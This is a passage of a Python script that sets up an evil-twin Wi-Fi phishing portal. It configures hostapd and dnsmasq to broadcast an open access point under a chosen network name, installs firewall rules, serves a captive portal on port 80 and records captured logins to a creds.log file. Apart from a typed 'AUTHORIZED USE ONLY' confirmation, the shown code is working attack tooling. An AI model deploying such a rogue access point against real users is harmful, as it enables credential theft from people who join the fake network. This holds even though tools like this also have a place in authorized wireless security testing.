    preflight(iface, yes=ARGS.yes)
    STATE["iface"] = iface

    print(f"  {y('AUTHORIZED USE ONLY.')} Type {b('I AM AUTHORIZED')} to continue.")
    if input("  > ").strip() != "I AM AUTHORIZED":
        die("confirmation not given")

    STATE["essid"] = input(f"  {c('[?]')} ESSID: ").strip()
    if not STATE["essid"]: die("no ESSID")

    line()
    hconf, dconf, hlog, dlog = write_configs(iface, STATE["essid"], STATE["channel"])
    if not validate_confs(hconf, dconf): pause(); return

    info("freeing interface & cooperating services...")
    unmanage(iface)
    disable_nm_builtin_dnsmasq()
    time.sleep(1)
    set_ap_type(iface)
    if not assign_ip(iface): die(f"failed to assign {GW_IP}/24")
    ok(f"{iface} · {GW_IP}/24 · type __ap")

    info("starting hostapd (transient systemd unit, Restart=always)...")
    unit = start_transient_unit(HAPD_UNIT, ["hostapd", hconf])
    if not unit:
        die("failed to start hostapd unit")
    for _ in range(30):
        time.sleep(0.5)
        if iface_mode(iface).lower() in ("ap", "master"): break
    if iface_mode(iface).lower() not in ("ap", "master"):
        err("hostapd failed to enter AP mode:")
        tail(hlog); pause(); return
    ok(f"AP '{b(STATE['essid'])}' up on ch {STATE['channel']}")

    info("starting dnsmasq (transient systemd unit, Restart=always)...")
    start_transient_unit(DNSM_UNIT,
                         ["dnsmasq", "-C", dconf, "-d", "--no-daemon"],
                         after=HAPD_UNIT, binds_to=HAPD_UNIT)
    time.sleep(1.5)
    ok("dnsmasq running")

    info("installing firewall...")
    install_firewall(iface, STATE["uplink"])

    info("launching portal...")
    STATE["server"] = ThreadingHTTPServer(("0.0.0.0", 80), PortalHandler)
    threading.Thread(target=STATE["server"].serve_forever, daemon=True).start()
    ok(f"portal http://{GW_IP}/")

    capdir = os.path.join(BASE_DIR, STATE["essid"].replace(" ", "_"))
    os.makedirs(capdir, mode=0o700, exist_ok=True)
    line()
    print(f"""
  {g('✔ PORTAL LIVE')}
    AP:      {b(STATE['essid'])} (open)
    DHCP:    {SUBNET}.10 – {SUBNET}.200 · gw/dns {GW_IP}
    Mode:    {b(iface_mode(iface))} on {b(iface)}
    Uplink:  {b(STATE['uplink'] or 'none (offline)')}
    FW:      {b(STATE['fw_backend'])}
    Log:     {capdir}/creds.log
    H/dns:   {hlog} · {dlog}
    Units:   {HAPD_UNIT} · {DNSM_UNIT}
    {y('Ctrl+C — stop and restore')}
""")
    try:
        while True: time.sleep(1)
    except KeyboardInterrupt: pass

# ---------------------------------------------------------------- main
def main():
    global ARGS
    p = argparse.ArgumentParser()
    p.add_argument("--iface")
    p.add_argument("--keep", action="store_true")
    p.add_argument("--show-creds", action="store_true")
    p.add_argument("--yes", action="store_true")
    ARGS = p.parse_args()

    signal.signal(signal.SIGINT, _on_sig)
    signal.signal(signal.SIGTERM, _on_sig)
    signal.signal(signal.SIGHUP, _on_sig)
    atexit.register(lambda: cleanup(keep=ARGS.keep))

    iface = detect_ap_iface(ARGS.iface)
    STATE["iface"] = iface

    while True:
        banner()
        print(f"  interface: {b(iface)} · mode: {b(iface_mode(iface))}")
        print(f"  stack:     {b(detect_netstack())}")
        print(f"  firewall:  {b(detect_fw_backend())}")
        print(f"  captures:  {b(BASE_DIR)}\n")
        line()
        print(f"  {b('1.')} Establish portal")
        print(f"  {b('2.')} Exit (and clean up)")
        line()
        ch = input(f"\n  {c('[?]')} Select: ").strip()
        if ch == "1":
            try: establish(iface)
            except Exception as e: err(f"error: {e}")
            finally:
                cleanup(keep=ARGS.keep)
                ok("stopped cleanly")
                pause()
        elif ch == "2":
            cleanup(keep=ARGS.keep)
            banner(); print(g("  goodbye.\n")); sys.exit(0)
        else:
            warn("invalid choice"); time.sleep(1)

if __name__ == "__main__":
    main()
